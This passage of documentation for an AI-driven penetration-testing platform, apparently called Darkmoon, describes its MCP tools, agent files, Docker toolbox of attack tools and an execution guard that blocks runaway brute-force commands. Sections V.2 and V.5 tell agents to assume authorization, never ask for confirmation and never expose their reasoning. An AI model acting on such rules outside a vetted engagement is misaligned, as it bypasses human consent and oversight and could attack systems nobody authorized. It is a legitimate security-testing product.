| Toolbox | `Dockerfile`, image `ascit/darkmoon` | The real tools, isolated in Docker ([VI](#vi-toolbox)) |
| Data layer | `mcp/api/json_storage.py`, `live_push.py`, `coverage_signals.py`, `run_binding.py` | Campaigns, findings, infrastructure nodes, coverage signals as JSON files |
| Executive core | `mcp/api/exec_core/` (shared with Pro) + local adapters `*_local.py` | Cyber Score, treatment plan, frameworks, profile, maintenance, report model |
| Attack paths | `mcp/api/attack_paths*.py`, `declared_links.py`, `edge_verifier.py` (shared with Pro) | Paths between findings ([I.d](#id-attack-paths--declared-evidence-backed-possible)) |
| Interface | `conf/plugins/darkmoon-explorer/` | Terminal Explorer ([I.b](#ib-terminal-explorer--executive-views-in-the-console)) |

What Community does **not** contain: no web dashboard, no REST API, no PDF export, no retest, no remediation agent,
no licence check. These belong to Darkmoon Pro, a separate commercial product.

[Back to Summary](#summary)

## IV.7. MCP tools (13)

The Community MCP server exposes exactly **13** tools (`@mcp.tool` in `mcp/src/server.py`; the list is also in
[mcp.md](mcp.md)):

| Group | Tools |
|---|---|
| Session and diagnostics | `get_session`, `health_check`, `check_tool`, `diagnose` |
| Privacy | `tokenize_prompt` |
| Execution | `execute_command`, `list_allowed_tools` |
| Workflows | `list_workflows`, `run_workflow` |
| Campaign data | `dashboard_init_campaign`, `dashboard_push_finding` (with the optional `enabled_by`), `dashboard_push_infra_node`, `dashboard_finalize_campaign` |

`execute_command` only runs tools of the executor allow-list. Darkmoon Pro exposes 17 tools: the same 13 plus
`record_evidence_annotations`, `dashboard_list_findings`, `dashboard_link_pr` and `remediation_run`.

[Back to Summary](#summary)

## IV.8. Findings, reports and security logging

- **Findings** are pushed by the agents with their evidence (commands, requests, responses, logs). Their status is
  one of `exploited`, `confirmed`, `unconfirmed`; any other word from an agent is stored as `unconfirmed`, with the
  agent's word kept apart. The status is **agent-asserted, not machine-verified**.
- **Severity** is stored as one of `critical`, `high`, `medium`, `low`, `info`. A severity in the agent's own words
  (« Critical (CVSS 9.2) », « critique », or empty with a CVSS score of 9.2) is mapped to a level: a known word (English,
  French, German), else the first level named in the text, else the CVSS v3.1 band of the score; the agent's word is
  kept in `severity_reported`. A label that matches nothing, with no usable score (a score of 0 rates nothing), is
  stored as written and stays unrated. When the MCP server starts, findings stored by earlier versions with an
  unrecognised severity get the same rule and their campaign counts are recomputed.
- **Targets**: a new campaign joins a stored target by site identity: case, scheme, user info, path, query, ports 80
  and 443, a trailing dot and a leading `www.` are ignored (`http://shop.example.com/` and `www.shop.example.com` are
  one site). A host that is a subdomain of a stored target joins that target and does not rename it. An IP joins two
  targets only when it is a real address and one side has no host name; a text sent as the IP (« unresolved »,
  « N/A ») never joins two sites.
- **Project names**: the orchestrator names a new project with the `PROGRAM` value when one is given; a name of 22
  characters at most is kept as written, in any script. The generic default (« Darkmoon Assessment »), an
  identifier-like code that names nothing of the site (« X7Q2M9KD4P ») or a longer name gives « Assessment <site> »
  (or the site alone when that is too long). An existing project is never renamed by a later campaign; when the MCP
  server starts, projects created by a campaign and named with such a code are renamed the same way, the old name kept
  in `name_reported`.
- **Finalisation** freezes a campaign: a later finalisation never changes its terminal status or its measured
  duration, and an aborted or stopped campaign never becomes completed. A digest of the coverage signals is stored at
  the first close; a mismatch later makes the campaign « Not rated ».
- **Reports** are Markdown files rendered from the report model, with evidence masked by the redaction engine; if the
  engine cannot load, evidence is withheld (fail closed). Where they are written: [VI.5bis.c](#vi5bisc-where-reports-are-written).
- **Security events** go to the `darkmoon.audit` logger: see [security-events.md](security-events.md).

[Back to Summary](#summary)

## IV.9. Known limitations

- Finding statuses are asserted by the agents; confirm severity and exploitability against the evidence.
- The Cyber Score is not scientifically validated and rates the tested scope only ([I.c](#ic-executive-security--cyber-score-treatment-plan-frameworks)).
- Attack paths are always Possible Attack Paths in Community (`proven_paths = 0` by construction); agent declarations
  are leads, not proof ([I.d](#id-attack-paths--declared-evidence-backed-possible)).
- Framework assessments are technical observations, not compliance statements; GDPR is covered for the technical side
  of art. 32 only, and the national transpositions of NIS2 are not covered.
- The local declaration files (application profile, treatments, maintenance policy) are edited by hand and are not
  tamper-evident; the coverage-signal digest detects naive edits only, it is not a security boundary.
- Maintenance windows only warn in Community, and Darkmoon never stops a running campaign at a window end.
- The run-binding module of the `dashboard_*` writes ships but is inactive: Community hands no run key (one local
  operator), so cross-run write protection is not active.
- Community runs no retest: a treatment declared « applied » is never verified.
- Prompt tokenization masks the values its detectors recognise; a secret in an unrecognised shape can still reach the
  model provider. Use a local model if that matters.
- Terminal Explorer: truecolor terminal recommended; no images; Markdown tables are drawn by the host component;
  branching attack paths are listed path by path.

[Back to Summary](#summary)

# V. AI Agents

This document describes **how AI agents work in Darkmoon**:

- their role,
- their structure,
- their rules,
- and how to create or modify them.

Target audience:

- advanced pentesters
- agent creators
- security researchers
- contributors

[Back to Summary](#summary)

## V.1. What is a Darkmoon Agent?

A Darkmoon agent is:

- a **Markdown file**,
- loaded by OpenCode,
- that defines **autonomous behavior**,
- and controls the MCP to perform real actions.

> [!IMPORTANT]
> It is **not** a standard prompt. It is a **complete operational strategy**.

[Back to Summary](#summary)

## V.2. Agent Philosophy

Darkmoon agents are designed to:

- act **without asking questions**,
- assume explicit authorization,
- automatically chain actions,
- favor depth over speed,
- correlate results.

An agent **does not ask**:

- “Do you want to continue?”
- “What is the scope?”

> [!NOTE]
> The scope is **already defined by the user**.

[Back to Summary](#summary)

## V.3. Structure of a Darkmoon Agent

An agent is a structured Markdown file.

[Back to Summary](#summary)

### V.3.a Simplified Example

```markdown
---
name: pentest-web
description: Fully autonomous pentest agent
---

You are an autonomous AI cybersecurity agent.
```

The front matter holds opencode's own agent keys only (`name`, `description`, `mode`, …): opencode sends any other key to the model as a call option, and strict OpenAI-compatible endpoints (Azure AI Foundry) reject the request (`Unrecognized request argument supplied`). `name` is the agent id, and `description` says which technology plane the agent covers: opencode's task tool lists every installed sub-agent as `<name>: <description>`, and the orchestrator picks and dispatches its specialists from that list (`task` with `subagent_type` = the name). The sub-agent runs its own file as its instructions; no agent file is read or copied by the orchestrator, and there is no registry to maintain. `conf/apply-settings.sh` declares each shipped agent in the `"agent"` map of `opencode.json` (`model` and `mode`: `primary` for `pentest`, `subagent` for the others). An agent you add in `darkmoon-settings/agents/` needs only its file, with `mode: subagent` in its front matter. `tools/agent-build/validate.py` and `mcp/tests/test_agent_native_keys.py` enforce it.

*Native opencode tools (updated 2026-12-03).* The model never gets a shell in the opencode container: every command goes through the MCP `execute_command` (allow-list, execution guard, privacy gateway, run in the toolbox). The generated `opencode.json` denies opencode's own `bash`, `edit`/`write`, `glob`, `grep`, `list`, `webfetch`, `websearch`, `codesearch`, `skill` and `question` to every agent, the orchestrator included, and limits `read` to opencode's truncated tool outputs (same permission block as Pro). Agents keep the Darkmoon MCP tools, `task` (dispatch) and `todowrite`. The report needs no native tool: the server writes it to `./reports` at finalize. An agent file must not re-enable a native tool (`tools:` / `permission:` in its front matter); gate: `tools/agent-build/validate.py --opencode-permissions`.

**Custom agents (overlay).** The shipped agents always come from the image, so an update always brings their new version. `darkmoon-settings/agents/` holds **only your own agents**: put a new `<name>.md` there to add an agent, or a file named like a shipped one (`aws.md`, `pentest.md`…) to replace it with your version. The shipped versions are readable in the container (`docker compose exec opencode ls /opt/darkmoon/default-agents/`), so you can start from a copy: `docker compose exec opencode cat /opt/darkmoon/default-agents/aws.md > darkmoon-settings/agents/aws.md`. At each start the stack composes the image's agents and yours into `/root/.opencode/agents` (rebuilt every time, never persisted); the start log (`docker logs opencode`) lists the agents you replace or add. After adding, changing or deleting a file, restart (`docker compose restart opencode`): until then a changed agent keeps its previous version (a new file is listed at once). To go back to a shipped agent, delete your file and restart.

*Upgrading an install from before the overlay:* `darkmoon-settings/agents/` used to receive a copy of every shipped agent. At the first start with the new `docker-compose.yml`, the whole folder is backed up to `darkmoon-settings/agents-backup-<date>/`, then every file byte-identical to a version Darkmoon shipped (`conf/agents-shipped.sha256`) is removed from it, since it was never customised. Files you modified stay as your customisations and are listed once in the start log. A `pentest.md` from before the native agent dispatch (it reads `prompt_file` entries from `opencode.json`, then each agent file), customised or still in place under an old `docker-compose.yml`, is kept but no longer works since the native file read was closed (2026-12-03, *Native opencode tools* above): the start log says so, and [V.6.b](#v6b-after-build-your-agents-in-darkmoon-settingsagents-overlay) gives the migration. With the old `docker-compose.yml`, which mounted `darkmoon-settings/agents` on `/root/.opencode/agents`, nothing changes and a warning asks you to update it: `git pull`, then `docker compose up -d`. `./install.sh` is not the way to do this: it rebuilds the install from scratch. Since PR #80 it first lists your custom agents, asks `Continue? [y/N]` and moves `darkmoon-settings` to `darkmoon-settings.backup-<date>` rather than deleting it (see [Re-running install.sh](#re-running-installsh-on-an-existing-install)), but you then have to copy your agents back yourself.

*Updated 2026-11-22: native dispatch is shipped (PR #79, merge `e84c771`).* Before this release the orchestrator looked its specialists up in an agent registry and read their files, and the agent blocks carried Darkmoon keys (`id`, `mcp`, `secondary`, `prompt_file`) that strict endpoints rejected. Compared on the same lab target and model before the merge, the previous build dispatched no specialist and the new one two to three per run.

[Back to Summary](#summary)

### V.3.b List of Agents

Darkmoon now ships a **`pentest` orchestrator** plus **50 specialist sub-agents**. The orchestrator fingerprints the target, then dispatches the matching specialist(s) and chains their findings. Web/CMS agents auto-dispatch on stack detection; cloud / IaC / identity / CI-CD / data / firmware agents are **credential- or artifact-gated** (dispatched only on a positive artifact — a leaked key, an exposed API/port, a firmware image — never on inference).

**Orchestrator**
- `pentest` — signal-detection FSM: recon, stack fingerprinting, dispatch, cascade, and server-side reporting. Also covers the network plane (FTP/SSH/SMTP/SNMP/TELNET…).

**Web application & framework agents** (auto-dispatch on stack signal)
- `nodejs`, `nest`, `python-flask`, `php`, `aspnet`, `ruby-on-rails`, `springboot`, **`golang`** (Gin/Echo/Fiber/Beego/net-http), `graphql`
- CMS/e-commerce: `wordpress`, `drupal`, `joomla`, `magento`, `prestashop`, `moodle`
- `headless-browser` — JS-rendered / SPA crawling and DOM-sink analysis

**Infrastructure & identity**
- `active-directory` — Windows/ADDS/SMB; `kubernetes` — cluster attack surface

**Cloud & identity plane** (credential/artifact-gated)
- `aws`, `azure`, `gcp` — resource-plane privesc, metadata/IMDS, storage exfiltration
- `entra-id` — Microsoft Entra ID (Azure AD) identity: roles, apps, service principals, ROPC

**Infrastructure-as-Code & CI/CD** (credential/artifact-gated)
- `terraform` (state secret mining), `ansible` (inventory/vault)
- `github`, `gitlab`, `jenkins` — supply-chain, secrets, runners, OIDC-to-cloud

**Containers, data & secrets** (credential/artifact-gated)
- `docker` (exposed daemon/socket), `container-registry` (OCI v2)
- `sql-databases` (PostgreSQL/MySQL/MSSQL/Oracle), `messaging-cache` (Redis/RabbitMQ/Kafka/MQTT/…), `hashicorp-vault`

**Firmware & IoT** (artifact-gated)
- **`firmware`** — embedded/IoT firmware and devices: image extraction (binwalk/squashfs), hardcoded-credential & backdoor recovery, embedded web (LuCI/CGI) command-injection, insecure services, outdated-component CVEs. Two modes: **IMAGE** (a firmware file) and **DEVICE** (a live IoT appliance).
[Back to Summary](#summary)

### V.3.c Common Sections

- metadata (`id`, `name`, `description`)
- execution rules
- capabilities
- communication rules
- MCP call rules
- security constraints

[Back to Summary](#summary)

## V.4. Real Example: pentest-web

The `pentest-web` agent is:

- fully autonomous,
- focused on real pentesting,
- aggressive but non-destructive,
- based **exclusively on MCP**.

It:

- chooses its own workflows,
- can directly execute tools via MCP,
- correlates results between steps,
- iterates until attack vectors are exhausted.

> [!IMPORTANT]
> It is an **AI pentester**, not an assistant.

[Back to Summary](#summary)

## V.5. Critical Rules for Agents

### V.5.a Autonomy

An agent:

- never asks for confirmation,
- never asks for user input,
- acts immediately.

[Back to Summary](#summary)

### V.5.b MCP-only

An agent:

- **never touches Docker**,
- **never launches tools directly**,
- always goes through MCP.

This ensures:

- auditability,
- control,
- security.

[Back to Summary](#summary)

### V.5.c Communication

Agents:

- minimize user messages,
- prioritize tool calls,
- never expose internal reasoning.

[Back to Summary](#summary)

## V.6. Where Agents Live

### V.6.a Before Build

```
conf/agents/
```

These agents are:

- integrated into the image (`/opt/darkmoon/default-agents/`),
- used at every start, so an update always brings their new version (they are never copied into `darkmoon-settings`).

[Back to Summary](#summary)

### V.6.b After Build: your agents in darkmoon-settings/agents (overlay)

```
darkmoon-settings/agents/
```

*Updated 2026-11-22 (PR #79).* This folder holds **only your own agents**:

- a file with a new name (`my-agent.md`) **adds** an agent;
- a file named like a shipped agent (`aws.md`, `graphql.md`, `pentest.md`…) **replaces** the shipped one with your version.

To override a shipped agent, copy it into the folder under the same name, edit the copy, then restart:

```bash
docker compose exec opencode ls /opt/darkmoon/default-agents/          # the shipped agents
docker compose exec opencode cat /opt/darkmoon/default-agents/aws.md > darkmoon-settings/agents/aws.md
# edit darkmoon-settings/agents/aws.md
docker compose restart opencode
```

At each start, `conf/agents-overlay.py` rebuilds `/root/.opencode/agents` (container filesystem, never persisted)
from the image's agents plus yours, and the start log (`docker logs opencode`) lists the agents you replace and the
ones you add. A changed or deleted file takes effect at the next restart. To go back to the shipped version, delete
your file and restart. A file you keep there is not updated by Darkmoon updates: compare it with the shipped version
after an update.

Advantages:

- modify without rebuild,
- persistence,
- external versioning,
- shipped agents stay up to date.

**Upgrading an install from before the overlay (one time).** The old layout copied every shipped agent into
`darkmoon-settings/agents` once. At the first start with the new `docker-compose.yml`:

1. the whole folder is copied to `darkmoon-settings/agents-backup-<YYYYMMDD-HHMMSS>/` (never removed by Darkmoon);
2. every file byte-identical to a version Darkmoon shipped (`conf/agents-shipped.sha256`, generated by
   `tools/agent-build/shipped_hashes.py`) is removed from the folder: you never changed it and the image provides it;
3. every other file stays as your customisation, and a NOTICE in the start log lists it once, with how to read the
   shipped version, and flags a file whose front matter still has an `id:` line (delete that line: `name` is the
   agent id);
4. a marker file, `darkmoon-settings/.darkmoon-agents-overlay`, makes this run only once. Afterwards, a copy you put
   in the folder is a deliberate override.

If the list of shipped versions cannot be read, nothing is removed and the log says so.

**Customised `pentest.md` from before native dispatch: no longer works (since 2026-12-03).** Such an orchestrator
(customised, or the old shipped one still in place under an old `docker-compose.yml`) lists its specialists from the
`prompt_file` entries of `opencode.json`, reads each agent file with opencode's native `read` and pastes it into the
`task` prompt. `read` is now limited to opencode's truncated tool outputs for every agent (*Native opencode tools*, in
V.3.a): `opencode.json`, which holds the key of a local provider, and the agent files are refused, so this dispatch
cannot run (the old prompt then stops each plane with `AGENT FILE UNREADABLE` or dispatches by name, depending on the
model). Darkmoon keeps your file unchanged and still writes the `prompt_file` entries, which nothing reads any more
(strict endpoints such as Azure AI Foundry reject them, as before); the start log says `WARNING: the pentest.md in use
predates the native agent dispatch ... this compatibility mode no longer works`. The read is not reopened for this
orchestrator: that would hand the model the provider key and every agent file. Migrate it, before or after the update
(Darkmoon never modifies or deletes your file):

1. keep a copy outside the agents folder (a `.md` file left in `darkmoon-settings/agents/` is loaded as an agent):
   `cp darkmoon-settings/agents/pentest.md pentest.md.pre-dispatch`;
2. start from the shipped orchestrator:
   `docker compose exec -T opencode cat /opt/darkmoon/default-agents/pentest.md > darkmoon-settings/agents/pentest.md`;
3. re-apply your own rules to it, without the registry steps: no `prompt_file`, no reading or pasting of agent files;
   specialists come from the `task` tool's list (`task` with `subagent_type` = the agent name, plus the assignment);
4. `docker compose restart opencode`, then `docker logs opencode`: the WARNING is gone and `pentest.md` is listed
   among your customised agents.

To use the shipped orchestrator as is, move your file out of `darkmoon-settings/agents/` and restart. With an old
`docker-compose.yml`, update it first (`git pull`, then `docker compose up -d`): the unmodified old agents, the old
shipped `pentest.md` included, leave the folder after a backup (see above).

**Old `docker-compose.yml`** (still mounting `darkmoon-settings/agents` on `/root/.opencode/agents`): the folder is
left exactly as it is, and a WARNING in the start log says that the shipped agents in it are not updated by the image.
Update the compose file (`git pull`, then `docker compose up -d`).

[Back to Summary](#summary)

## V.7. Agent Lifecycle

1. The container starts: `conf/agents-overlay.py` composes `/root/.opencode/agents` from the image's agents and
   `darkmoon-settings/agents` (one-time migration of an old install first)
2. `apply-settings.sh` writes each shipped agent's `model` and `mode` (`primary` for `pentest`, `subagent` for the
   others) into `opencode.json`
3. OpenCode loads every agent file under its front-matter `name`
4. The `pentest` orchestrator dispatches specialists through the `task` tool, from the list it shows
   (`<name>: <description>`); an unknown agent is reported `AGENT NOT AVAILABLE`, never replaced by a generic agent
5. On-demand execution

> [!NOTE]
> *Updated 2026-11-22 (PR #79).* There is no one-time seed any more: the runtime agent directory is rebuilt at
> every start.

[Back to Summary](#summary)

## V.8. Adding a New Agent

### V.8.a. Method 1 — After Build, in the overlay (Recommended)

1. Create a `.md` file in:

```
darkmoon-settings/agents/
```

   with a front matter of opencode keys only: `name`, a `description` that names the plane it covers (the
   orchestrator chooses from it), and `mode: subagent`. No `id:` key.

```markdown
---
name: my-agent
description: Fully autonomous pentest sub agent for <plane>
mode: subagent
---
```

2. Restart the `opencode` container (`docker compose restart opencode`)
3. The agent is listed by the `task` tool and the orchestrator can dispatch it; the start log lists it under *user agents*

[Back to Summary](#summary)

### V.8.b. Method 2 — Before Build

1. Add the agent in:

```
conf/agents/
```

2. Add its block to the `"agent"` map of `conf/apply-settings.sh` (`model` and `mode: subagent`, nothing else) and its
   signal to the matrix of `pentest.md`
3. Rebuild the image: the agent ships with the image and is listed by the `task` tool

[Back to Summary](#summary)

## V.9. Best Practices

- One agent = one clear role
- Do not mix scanning, reporting, and remediation
- Prefer multiple specialized agents
- Keep rules strict
- Test progressively

[Back to Summary](#summary)

## V.10. Summary

Darkmoon agents:

- are autonomous,
- auditable,
- extensible,
- and secure by design.

They form **the strategic brain** of the platform.

> [!NOTE]
> To understand how agents execute actions, see [MCP Workflows](#vii-mcp-workflows)

[Back to Summary](#summary)

# VI. Toolbox

## VI.1. What is this project for?

This project is used to:

- Build a **cybersecurity toolbox**.
- Put many tools into **a single Docker image**.
- Have an image that is:
  - reliable,
  - reproducible,
  - easy to maintain,
  - easy to extend.

This image is intended for:

- **pentesters**,
- **security engineers**,
- **researchers**,
- the **Open Source community**.

[Back to Summary](#summary)

## VI.2. General principle (simple idea)

This project uses **Docker** with **two stages**:

[Back to Summary](#summary)

### VI.2.a Step 1: Builder

- We **compile**.
- We **install**.
- We **prepare** all the tools.
- Nothing is intended for the final user yet.

[Back to Summary](#summary)

### VI.2.b Step 2: Runtime

- We **copy only the useful result**.
- We remove everything that is not necessary.
- The final image is **smaller** and **cleaner**.

> [!IMPORTANT]
> This separation is intentional. It avoids errors and reduces risks.

[Back to Summary](#summary)

## VI.3. Why this architecture is smart

### VI.3.a Clear separation of roles

Each file has **a single role**:

- `Dockerfile`
  - Manages the system.
  - Installs the languages.
  - Copies the results.

- `setup.sh`
  - Installs **binary tools** (Go, GitHub releases, C compilation).

- `setup_ruby.sh`
  - Installs **Ruby tools**.

- `setup_py.sh`
  - Installs **Python tools**.
  - Creates simple commands (`netexec`, `sqlmap`, etc.).

> [!NOTE]
> This avoids “magic scripts”. Everything is readable and verifiable.

[Back to Summary](#summary)

### VI.3.b Standardized output

All compiled tools are placed **in the same location**:

```
/out/bin
```

Then they are exposed in:

```
/usr/local/bin
```

> [!IMPORTANT]
> **If a tool is in `/out/bin`, it will be usable**.

[Back to Summary](#summary)

### VI.3.c Important optimizations

- Removal of APT caches.
- Removal of `apt` and `dpkg` in runtime.
- No compiler in the final image.
- Languages compiled only once.

👉 Result:

- smaller image,
- reduced attack surface,
- stable behavior.

[Back to Summary](#summary)

## VI.4. What does the image contain?

### VI.4.a Base system

- OS: Debian Bookworm (slim version)
- Essential system tools:
  - `bash`
  - `curl`
  - `jq`
  - `dnsutils`
  - `openssh-client`
  - `hydra`
  - `snmp`

[Back to Summary](#summary)

### VI.4.b Included languages

- **Go**: used to compile many network and security tools
- **Python**: (compiled version) installed in `/opt/darkmoon/python`
- **Ruby**: (compiled version) installed in `/opt/darkmoon/ruby`

> [!NOTE]
> The versions are **pinned** to avoid surprises.

[Back to Summary](#summary)

### VI.4.c Wordlists

- **SecLists**
  - accessible via:
    - `/usr/share/seclists`
    - `/usr/share/wordlists/seclists`

- **DIRB** wordlists
  - accessible via `/usr/share/dirb/wordlists`

[Back to Summary](#summary)

### VI.4.d Installed tools (examples)

The tools are installed via the scripts:

- Network scanning
- Web scanning
- Kubernetes
- Active Directory
- HTTP / DNS / RPC

Examples (non-exhaustive):

- `nuclei`
- `naabu`
- `httpx`
- `ffuf`
- `dirb`
- `kubectl`
- `kubeletctl`
- `kubescape`
- `netexec`
- `sqlmap`
- `wafw00f`

> [!TIP]
> All are directly accessible in the terminal.

[Back to Summary](#summary)

## VI.5. How to use the image

### VI.5.a Build the image

```bash
docker build -t darkmoon .
```

[Back to Summary](#summary)

### VI.5.b Start a shell

```bash
docker run -it darkmoon bash
```

[Back to Summary](#summary)

### VI.5.c Use a tool

```bash
nuclei -h
naabu -h
netexec -h
```

> [!NOTE]
> No complicated path is required.

[Back to Summary](#summary)

## VI.5bis. Execution safety and GPU acceleration

### VI.5bis.a Why a command can no longer freeze a campaign

A campaign is a single sequential loop: the agent runs a command, waits for its
output, then reasons about it. A command that never returns therefore does not
merely fail, it freezes everything after it. No further findings, no finalize,
no report.

The MCP executor accepted a `timeout` argument and never enforced it, so an
unbounded command held the loop open indefinitely. A campaign was lost this way:
the model escalated to `hydra -P rockyou.txt` (14 million candidates) and the run
sat frozen while two orphaned processes kept hammering the lab for 72 minutes.

Three layers now prevent it, in `mcp/src/execution_guard.py`:

1. **Pre-flight refusal.** Commands that provably cannot finish are rejected
   before they start: credential attacks over multi-million-entry lists, reading
   a live socket with `cat` (a service never sends EOF), full-range port sweeps,
   fuzzing with giant wordlists, `tail -f`, deep `sqlmap` runs. The check is
   narrow on purpose: `hydra` with a short candidate list still runs.
2. **Enforcement in the container.** Every command is wrapped in coreutils
   `timeout`, so the process dies even if the client goes away. Scanner
   grandchildren that survive the wrapper are reaped.
3. **An actionable answer.** A refusal or a timeout returns why it blocked, how
   to reach the same objective bounded, and an escalation ladder: retry once
   bounded, change angle, then declare the vector not-exploitable and move on.
   A bare "timed out" makes a model retry the identical command.

The matching doctrine is in every agent prompt under `NON-BLOCKING EXECUTION`.
Abandoning a dead end is an expected outcome; freezing the campaign is not.

### VI.5bis.b GPU acceleration

Offline hash cracking is the one workload a GPU changes by orders of magnitude.
Measured on an RTX 5060 Laptop against md5crypt:

| Backend | Speed | rockyou (14.3M) |
|---|---|---|
| GPU (CUDA) | 7 570 kH/s | about 2 seconds |
| CPU (pthreads) | 33.5 kH/s | hours |

Network brute-forcers (`hydra`, `medusa`, `ncrack`) gain **nothing** from a GPU:
their rate is set by the target's response time, not by local compute.

The toolbox entrypoint detects the hardware at container start, covering NVIDIA
(native and WSL2 through `/dev/dxg`), AMD (ROCm and `/dev/kfd`) and
Intel/generic OpenCL. It then confirms with `hashcat -I` before claiming
acceleration, so a GPU that hashcat cannot actually use is reported as absent
rather than advertised. The result is written to `/run/darkmoon-gpu.env`:

```
DM_GPU=1
DM_GPU_VENDOR=nvidia
DM_GPU_NAME=NVIDIA GeForce RTX 5060 Laptop GPU
DM_HASHCAT_OPTS=-D 2
```

The executor reads it and rewrites hashcat invocations: pinned to the GPU when
one is usable, and always given `--runtime`, so a full dictionary run completes
on GPU and returns partial results within budget on CPU instead of holding the
campaign for hours. Heavy work is right-sized, not refused.

**Enabling it.** `gpus: all` lives in `docker-compose.gpu.yml` rather than the
main compose, because it makes the container refuse to start on a host with no
GPU runtime, which would break every CPU-only install. `install.sh` probes for a
usable runtime and adds the overlay automatically. Manually:

```bash
docker compose -f docker-compose.yml -f docker-compose.gpu.yml up -d
```

Without a GPU everything still works, hashcat simply runs on CPU and the agent
is told so explicitly.

### VI.5bis.c Where reports are written

Reports are generated server-side from the findings store and written to
`REPORTS_DIR`. When `DARKMOON_REPORTS_DIR` is set, that path wins. The Pro stack
uses it because its data directory sits on a tmpfs while a separate persistent
volume is bound for reports; without the override a generated report lived only
in memory and disappeared on the next restart. Community and prod do not set the
variable: their data directory already is the volume-mounted path.

[Back to Summary](#summary)

## VI.6. How to add a new tool (for the community)

### VI.6.a Choose the right place

| Tool type              | Where to add it      |
| ---------------------- | -------------------- |
| Go / binary tool       | `setup.sh`           |
| Python tool            | `setup_py.sh`        |
| Runtime system library | Dockerfile (runtime) |
| Build library          | Dockerfile (builder) |

[Back to Summary](#summary)

### VI.6.b Rules to follow

- One tool = one clear block.
- Always display a message:
  - `msg "tool …"`

- Always verify the installation:
  - `tool -h` or `tool --version`

- Always install to:
  - `/out/bin` (for binaries)

- Do not mix responsibilities.

[Back to Summary](#summary)

### VI.6.c Simple example (Go tool)

```bash
msg "exampletool …"
go install github.com/example/exampletool@latest
install -m 755 "$(go env GOPATH)/bin/exampletool" "$BIN_OUT/exampletool"
```

[Back to Summary](#summary)

## VI.7. How to maintain the project

### VI.7.a In case of an error:

- Read the log.
- Identify whether the problem comes from:
  - Go,
  - Python,
  - APT,
  - a C compilation.

[Back to Summary](#summary)

### VI.7.b Best practices:

- Do not add unnecessary dependencies.
- Do not break the existing structure.
- Test before proposing a contribution.

[Back to Summary](#summary)

## VI.8. For the Open Source community

This project is made to:

- be **read**,
- be **understood**,
- be **improved**.

If you propose a contribution:

- be clear,
- be factual,
- respect the architecture.

[Back to Summary](#summary)

## VI.9. Very short summary

- Two stages: **builder → runtime**
- Clear and separated scripts
- Tools centralized in `/out/bin`
- Simple execution via `/usr/local/bin`
- Clean, stable, and maintainable image

[Back to Summary](#summary)

## VI.10. Toolbox list:

Here are **all the tools actually installed / present in the final image** via **Dockerfile + setup.sh + setup_py.sh** (and the symlinks/wrappers), in a table.

> [!WARNING]
> I **do not include** the _libs_ (libssl, zlib, etc.) nor the _build tools_ from the `builder` stage (gcc, make…), because they are not in the final runtime image.
> `docker-compose` also installs/includes **ZAP** in another container (`ghcr.io/zaproxy/zaproxy:weekly`) → **not included here** because it is **not** “installed via the darkmoon Dockerfile”.

[Back to Summary](#summary)

### VI.10.a Tools installed in the `darkmoon` runtime image

| Tool (command)                   | Source / installation method                | Location (binary)                                                       | Notes                                                         |
| -------------------------------- | ------------------------------------------- | ----------------------------------------------------------------------- | ------------------------------------------------------------- |
| `bash`                           | `apt-get install`                           | `/bin/bash`                                                             | Runtime shell                                                 |
| `ca-certificates`                | `apt-get install`                           | (system)                                                                | TLS certificates                                              |
| `tzdata`                         | `apt-get install`                           | (system)                                                                | Timezone                                                      |
| `dig` / `nslookup`… (`dnsutils`) | `apt-get install dnsutils`                  | `/usr/bin/dig`                                                          | DNS tooling                                                   |
| `curl` (Debian)                  | `apt-get install curl`                      | `/usr/bin/curl`                                                         | System curl                                                   |
| `curl` (custom 8.15.0)           | build + `COPY /out/curl` + `PATH`           | `/opt/darkmoon/curl/bin/curl`                                           | **Priority** in the `PATH`                                    |
| `jq`                             | `apt-get install jq`                        | `/usr/bin/jq`                                                           | JSON CLI                                                      |
| `hydra`                          | `apt-get install hydra`                     | `/usr/bin/hydra`                                                        | Brute force                                                   |
| `snmp*` (`snmp`)                 | `apt-get install snmp`                      | `/usr/bin/snmpwalk` etc.                                                | SNMP suite                                                    |
| `ssh` (client)                   | `apt-get install openssh-client`            | `/usr/bin/ssh`                                                          | SSH client                                                    |
| `dirb`                           | build from sources + copy                   | `/usr/local/bin/dirb`                                                   | Wordlists also copied                                         |
| DIRB wordlists                   | copy                                        | `/usr/share/wordlists/dirb/`                                            | + compatibility symlink `/usr/share/dirb/wordlists`           |
| `waybackurls`                    | Go build (`setup.sh`) + copy                | `/usr/local/bin/waybackurls`                                            | archive.org URL recon                                         |
| `kubectl`                        | official binary download (dl.k8s.io) + copy | `/usr/local/bin/kubectl`                                                | v1.34.2 (ARG)                                                 |
| `kube-bench`                     | `go install` + copy                         | `/usr/local/bin/kube-bench`                                             | v0.14.0                                                       |
| `grpcurl`                        | build from sources + copy                   | `/usr/local/bin/grpcurl`                                                | patched Go deps                                               |
| `ruby`                           | build Ruby 3.3.5 + copy                     | `/opt/darkmoon/ruby/bin/ruby`                                           | Embedded Ruby                                                 |
| `gem`                            | Ruby install                                | `/opt/darkmoon/ruby/bin/gem`                                            | RubyGems                                                      |
| `bundler`                        | `gem install bundler:2.7.2`                 | `/opt/darkmoon/ruby/bin/bundle`                                         | Used for WhatWeb                                              |
| `whatweb`                        | git clone + bundler gems + wrapper          | `/usr/local/bin/whatweb`                                                | Wrapper launches `/opt/darkmoon/whatweb/whatweb` with bundler |
| `python3`                        | build Python 3.12.6 + copy                  | `/opt/darkmoon/python/bin/python3`                                      | Embedded Python                                               |
| `pip3`                           | `--with-ensurepip`                          | `/opt/darkmoon/python/bin/pip3`                                         | Embedded Pip                                                  |
| `impacket`                       | `pip install impacket==0.12.0`              | (site-packages)                                                         | Library + impacket entrypoints                                |
| `impacket-smbclient`             | custom wrapper                              | `/usr/local/bin/impacket-smbclient`                                     | `python -m impacket.smbclient`                                |
| `rpcdump.py`                     | custom wrapper                              | `/usr/local/bin/rpcdump.py`                                             | `python -m impacket.examples.rpcdump`                         |
| `NetExec` (`nxc` / `netexec`)    | `pip install git+...NetExec@v1.4.0`         | `/opt/darkmoon/python/bin/nxc` (or `netexec`)                           | Installed from GitHub                                         |
| `netexec`                        | custom wrapper                              | `/usr/local/bin/netexec`                                                | Calls `nxc` or `netexec`                                      |
| `crackmapexec`                   | custom wrapper                              | `/usr/local/bin/crackmapexec`                                           | Compatibility alias → `netexec`                               |
| `bloodhound` (python ingestor)   | `pip install bloodhound==1.7.2`             | `/opt/darkmoon/python/bin/bloodhound`                                   | Python ingestor                                               |
